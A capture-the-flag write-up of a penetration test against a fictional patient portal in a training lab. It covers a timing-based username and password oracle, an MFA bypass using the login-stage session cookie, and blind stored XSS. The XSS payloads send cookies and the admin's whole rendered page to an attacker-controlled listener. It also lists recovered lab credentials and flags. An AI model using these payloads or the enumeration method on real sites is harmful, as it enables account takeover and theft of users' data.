---
title: "HSM - Web HealthSmarter"
date: 2027-01-01
categories: [CTF, Web]
tags: [timing-attack, username-enumeration, password-spraying, mfa-bypass, xss, oob-exfiltration, httponly]
description: A full web application penetration test against a fictional patient portal, chaining a timing-based username/password oracle, an MFA logic flaw, and a blind stored XSS with out-of-band DOM exfiltration to compromise an admin account.
---

**Lab:** Hack Smarter Labs — *HealthSmarter* (Web)

### Objective

Health Smarter is releasing a new portal for patients and employees to manage appointments and healthcare data. You have been hired to perform a full web application penetration test against this portal. Identify all vulnerabilities and demonstrate impact by gaining access to the admin portal (if possible).

### Initial Access

After searching for breached credentials on DeHashed, a list of potential usernames and passwords was identified and provided as a starting point for this engagement.

---

## Techniques Used

`Technology fingerprinting` · `Directory/subdomain enumeration` · `Timing-based username enumeration` · `Timing-based password spraying` · `MFA logic bypass` · `Blind/stored XSS` · `Out-of-band (OOB) exfiltration` · `HttpOnly bypass via DOM exfiltration`

> **Attack path (TL;DR):** Fingerprint the stack as Node.js/Express → directory and subdomain enumeration come up mostly empty → the login endpoint's response **timing** leaks whether a username exists, even though the response body and status code look identical → build a custom timing-oracle script to find a valid username, then reuse it to find the matching password from the provided breach list → log in and land on an MFA page → discover the MFA step is purely cosmetic: the session cookie issued at login **already grants access** to `dashboard.html`, whether or not the OTP is ever verified → patient dashboard hands over **Flag 1** directly → a support-ticket feature accepts unsanitized HTML in its fields → confirm **blind XSS** via OOB callbacks, then target the admin who reviews tickets → the session cookie is `HttpOnly` so it can't be read directly, but the **entire rendered DOM** can be exfiltrated instead → the admin's dashboard HTML lands in our listener, containing **Flag 2**.

---

## Recon

### Technology Fingerprinting

```bash
curl -I http://10.1.188.87/login.html
```

```
HTTP/1.1 200 OK
X-Powered-By: Express
```

![Wappalyzer confirming the stack: Express web framework, Node.js, served from the login page](/assets/healthsmarter/01-wappalyzer-express-nodejs.png)

Confirmed on both fronts — this is a Node.js/Express application.

### Directory and Subdomain Enumeration

```bash
ffuf -u http://10.1.188.87//FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt
```

```
css                     [Status: 301]
dashboard.html          [Status: 302]
login.html              [Status: 200]
```

`admin.html` (case variations included) returns a flat `403`, while `dashboard.html` redirects straight back to `/login.html` — meaning it sits behind a valid session cookie that `ffuf` isn't sending.

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -H "Host: FUZZ.10.1.188.87" -u http://10.1.188.87 -fc 302
```

No subdomains found. With directory enumeration mostly a dead end, the path forward is the login flow itself.

![The Staff & Patient Portal login page](/assets/healthsmarter/02-login-page.png)

---

## Authentication — A Timing Oracle

Testing the login endpoint directly:

```http
POST /api/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":"admin"}
```

```http
HTTP/1.1 401 Unauthorized
{"success":false,"message":"Invalid username or password. Please try again."}
```

Every failed login returns the exact same status code and the exact same body — no obvious difference to enumerate usernames with. Burp Suite's Intruder can brute-force this, but it's slow. Instead of waiting on it, a custom multithreaded Python script was built to probe for something subtler: **response timing**.

### Why Timing?

If the backend only bothers to hash/compare a password when the username actually exists (short-circuiting immediately on an unknown username), a *valid* username will take measurably longer to reject than an *invalid* one — even though the HTTP response looks byte-for-byte identical.

### Username Enumeration

The script establishes a timing **baseline** using a random, guaranteed-invalid username (sampled multiple times, with mean and standard deviation calculated), then checks every candidate username from the provided breach list against that baseline — flagging any response that's a statistical outlier, along with any difference in status code, body, or headers as a sanity check.

```bash
python3 main.py -u usernames.txt -p "wrongpass" -t 10
```

```
[*] Baseline: status=401 length=77 avg_time=0.222s stdev=0.003s

[m.thompson@healthsmarter.hsm  ] status=401 len=77 time=0.507s  [*** ANOMALY ***]
    -> slow response 0.507s > 0.372s

[+] 1 username(s) with anomalous responses:
    - m.thompson@healthsmarter.hsm: slow response 0.507s > 0.372s
```

One clear outlier: `m.thompson@healthsmarter.hsm` takes more than double the baseline response time, despite an identical `401` and identical error body. That's enough to treat it as a confirmed valid username.

### Password Enumeration

The same approach, now fixed on that one username and sweeping the provided password list instead:

```bash
python3 main.py -w passwords.txt --username "m.thompson@healthsmarter.hsm" -t 10
```

```
[+] 1 password(s) with anomalous responses:
    - Care4All!: status 200 != baseline 401; length 39 != baseline 77; body differs from baseline; Set-Cookie: connect.sid=...
      body: '{"success":true,"redirect":"/mfa.html"}'
```

This time the anomaly isn't subtle at all — a `200` instead of `401`, a completely different response body, and a freshly issued session cookie. Valid credentials:

```
m.thompson@healthsmarter.hsm : Care4All!
```

---

## MFA — A Gate That Doesn't Actually Gate Anything

Logging in with the recovered credentials returns `{"success":true,"redirect":"/mfa.html"}` along with a session cookie, and the app redirects to an OTP verification page.

```http
POST /api/mfa/verify HTTP/1.1
Cookie: connect.sid=...

{"code":"123466"}
```

```http
HTTP/1.1 401 Unauthorized
{"success":false,"message":"Verification code expired."}
```

The MFA endpoint has no rate limiting at all, so brute-forcing the OTP is technically feasible — but there's a much simpler observation: the **session cookie issued at the login step** is the same cookie that `dashboard.html` checks for. The MFA step never actually gates access to the dashboard; it's just a page the frontend redirects to. Skipping it entirely and requesting `dashboard.html` directly, with the cookie from the login response, works immediately.

![The patient dashboard for Marcus Thompson, with Flag 1 visible directly under "Fictional Training Lab Flag" — labeled "MFA is hard"](/assets/healthsmarter/03-patient-dashboard-flag1.png)

**Flag 1** sits right there on the patient dashboard — reachable purely because the MFA check is cosmetic rather than enforced server-side on the protected route.

---

## The Helpdesk Ticket Feature — Finding Blind XSS

The dashboard includes a support-ticket form for patients to request record changes, billing questions, etc.:

```http
POST /api/tickets HTTP/1.1
Content-Type: application/json

{"subject":"test 2","message":"test 2"}
```

```http
HTTP/1.1 200 OK
{"success":true,"message":"Support ticket submitted successfully. A representative will review it shortly."}
```

A ticket review process implies a human — likely an admin — eventually opens and renders these tickets. That's a classic setup for **blind/stored XSS**: the payload doesn't execute for us, it executes later, for someone else.

### Confirming Which Field Fires

To find out which field (if any) actually gets rendered unsanitized, an out-of-band (OOB) payload was placed in the `User-Agent` header and in both the `subject` and `message` JSON fields simultaneously — each pointing at a distinct query string so the listener log would show exactly which one fired:

```http
POST /api/tickets HTTP/1.1
User-Agent: <img src=x onerror="new Image().src='http://10.200.154.148:8000/?Agent=Agent'">

{
  "subject": "<img src=x onerror=\"new Image().src='http://...:8000/?subject=subject'\">",
  "message": "<img src=x onerror=\"new Image().src='http://...:8000/?message=message'\">"
}
```

```bash
python3 -m http.server 8000
```

```
"GET /?message=message HTTP/1.1" 200 -
"GET /?message=message HTTP/1.1" 200 -
```

Only `message` ever calls back — confirming it's rendered without sanitization wherever tickets get reviewed, and firing more than once (suggesting the admin's ticket view polls or re-renders periodically).

---

## Exfiltration — Working Around HttpOnly

The obvious next move is stealing the admin's session cookie directly:

```json
{"message": "<img src=x onerror=\"new Image().src='http://...:8000/?cookie='+document.cookie\">"}
```

This comes back empty. The application sets `HttpOnly` on its session cookie, which blocks exactly this kind of JavaScript read — `document.cookie` simply has nothing to return.

But `HttpOnly` only protects the cookie itself, not the rest of the page. If the script executes in the admin's browser, it can still read and exfiltrate the **entire rendered DOM**:

```json
{
  "subject": "subject 1",
  "message": "<img src=x onerror=\"new Image().src='http://...:8000/?html='+encodeURIComponent(document.documentElement.outerHTML)\">"
}
```

```bash
python -m http.server 8000
```

```
"GET /?html=%3Chtml%20lang%3D%22en%22%3E... HTTP/1.1" 200 -
```

URL-decoding the captured payload and saving it as an HTML file reveals the admin's actual dashboard as they were viewing it:

![The exfiltrated admin dashboard DOM, showing it was rendered for "Dr. Elizabeth Kennedy (Admin)" on the Executive Staff Dashboard, with Flag 2 under "Administrative Flag"](/assets/healthsmarter/04-exfiltrated-admin-dashboard-flag2.png)

```html
<span id="userBadge">Dr. Elizabeth Kennedy (Admin)</span>
...
<div class="badge-flag">
  FLAG 2 (XSS &amp; Admin Exfiltration):
  HSM{35dca15a0eb94bd781f82ff45f070bff}
</div>
```

**Flag 2 recovered**, entirely through a stored XSS that never needed to read the session cookie at all — exfiltrating the rendered page itself was enough to fully reconstruct what the admin was looking at, including the flag meant to prove admin-level access.

---

## Appendix — Loot

```
m.thompson@healthsmarter.hsm : Care4All!              (recovered via timing-oracle username + password enumeration)
Flag 1 (MFA is hard)         : HSM{e78322f22ccb4eb8b4277e8491e00982}   (patient dashboard, MFA logic bypass)
Flag 2 (XSS & Admin Exfil)   : HSM{35dca15a0eb94bd781f82ff45f070bff}   (stored XSS → OOB DOM exfiltration of admin session)
```

### Techniques Used

`Technology fingerprinting` · `Directory/subdomain enumeration` · `Timing-based username enumeration` · `Timing-based password spraying` · `MFA logic bypass` · `Blind/stored XSS` · `OOB exfiltration` · `HttpOnly bypass via DOM exfiltration`
